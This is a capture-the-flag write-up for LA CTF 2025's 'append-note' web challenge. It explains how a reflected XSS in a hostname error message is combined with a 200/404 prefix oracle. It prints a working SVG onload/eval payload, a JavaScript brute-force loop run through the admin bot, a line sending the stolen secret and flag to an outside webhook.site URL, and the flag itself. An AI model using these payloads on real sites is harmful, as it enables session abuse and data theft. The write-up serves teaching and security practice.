# append-note Writeup

**CTF:** LA CTF 2025
**Category:** Web
**Flag:** `lactf{3V3n7U4LLy_C0N5I573N7_70_L34X}`

## TL;DR

Reflected XSS in an error message + an oracle that tells us if a note prefix exists = we can leak a secret character by character and grab the flag.

---

## The Challenge

We're given a simple "note appending" web app. Looking at the source code, here's what we're working with:

- A Flask app with a secret 8-character hex string stored as the first note
- An admin bot that visits URLs we give it (with a special cookie)
- A `/flag` endpoint that gives us the flag IF we know the secret

The goal is clear: somehow figure out that 8-character secret and get the flag.

## Finding the Vulnerabilities

### Vulnerability #1: Reflected XSS

Looking at the `/append` endpoint:

```python
@app.route("/append")
def append():
    # ... snip ...
    parsed_url = urlparse(redirect_url)
    if (
        parsed_url.scheme not in ["http", "https"]
        or parsed_url.hostname != urlparse(HOST).hostname
    ):
        return f"Invalid redirect URL {parsed_url.scheme} {parsed_url.hostname}", 400
```

See that last line? The `hostname` from our URL gets shoved directly into the error message with zero sanitization. Classic reflected XSS!

If we craft a URL like `http://<script>alert(1)</script>.com/`, the hostname becomes our XSS payload.

### Vulnerability #2: The Oracle (XS-Leak)

The `/append` endpoint has another interesting behavior:

```python
status = 200 if any(note.startswith(content) for note in notes) else 404
```

It returns **200** if any note starts with our content, **404** otherwise. Since the SECRET is stored as the first note, we can use this as an oracle:

- Send `content=0` → 404 (no note starts with "0")
- Send `content=1` → 404
- ...keep trying...
- Send `content=0` → 200! (SECRET starts with "0")

We can leak the entire 8-character secret one character at a time!

### The Catch

Both endpoints require the admin cookie. We can't just call these directly - we need to make the admin bot do it for us via XSS.

## Crafting the Exploit

### Step 1: Getting XSS to Work

The XSS is in the hostname, which creates some challenges:

1. **Hostnames get lowercased** - `decodeURIComponent` becomes `decodeuricomponent` (broken!)
2. **Can't use `/`** - URL parser treats it as a path separator
3. **Need to execute complex JavaScript** - loops, fetch requests, async/await

The trick is using the URL fragment (the `#` part). The fragment isn't sent to the server, but JavaScript can read it via `location.hash`.

Our XSS payload:
```html
<svg onload=eval(unescape(location.hash.slice(1)))>
```

This:
- Uses `<svg onload=...>` to trigger JavaScript
- Reads the URL fragment with `location.hash`
- Removes the `#` with `.slice(1)`
- Decodes URL encoding with `unescape()` (all lowercase - survives the hostname lowercasing!)
- Executes it with `eval()`

### Step 2: The URL Structure

We need to inject our XSS payload as a hostname. Using the `user@host` URL format helps:

```
http://a@<svg onload=eval(unescape(location.hash.slice(1)))>.com/
```

Python's `urlparse` extracts the hostname as:
```
<svg onload=eval(unescape(location.hash.slice(1)))>.com
```

### Step 3: The Payload

The JavaScript that actually leaks the secret and gets the flag:

```javascript
(async()=>{
  let s='';
  // Try each position (8 hex chars)
  for(let i=0;i<8;i++){
    // Try each hex digit
    for(let c of'0123456789abcdef'){
      let r=await fetch('/append?content='+s+c+'&url='+location.origin+'/');
      if(r.ok){  // 200 = prefix matches!
        s+=c;
        break;
      }
    }
  }
  // Got the secret, now get the flag
  let f=await(await fetch('/flag?secret='+s)).text();
  // Exfiltrate to our webhook
  fetch('https://webhook.site/xxx?s='+s+'&f='+f);
})()
```

### Step 4: Putting It All Together

The final exploit URL:

```
https://challenge.url/append?content=x&url=http%3A%2F%2Fa%40%3Csvg%20onload%3Deval%28unescape%28location.hash.slice%281%29%29%29%3E.com%2F#(async()=>{...payload...})()
```

When the admin bot visits this:
1. Server parses the URL, extracts hostname with XSS
2. Returns error: `Invalid redirect URL http <svg onload=...>.com`
3. Browser renders this, SVG triggers, runs our payload
4. Payload leaks SECRET via ~128 requests to `/append`
5. Payload fetches flag with the leaked secret
6. Payload sends everything to our webhook

## The Result

```
SECRET: 066785e0
FLAG: lactf{3V3n7U4LLy_C0N5I573N7_70_L34X}
```

The flag is leet speak for "Eventually Consistent to Leak" - a nice reference to the XS-Leak technique!

## Key Takeaways

1. **Always sanitize user input** - even in error messages!
2. **Status codes can leak information** - the 200 vs 404 oracle was the key
3. **URL parsing is weird** - hostnames can contain all sorts of characters
4. **Case sensitivity matters** - the lowercase hostname broke `decodeURIComponent`, but `unescape` saved the day
5. **URL fragments are powerful** - they let us smuggle payloads that bypass server-side checks

## Files

- `app.py` - The vulnerable Flask application
- `admin-bot.js` - Puppeteer bot that visits our URLs with admin cookie
- `exploit_url.txt` - The final exploit URL

---

*Solved during LA CTF 2025*
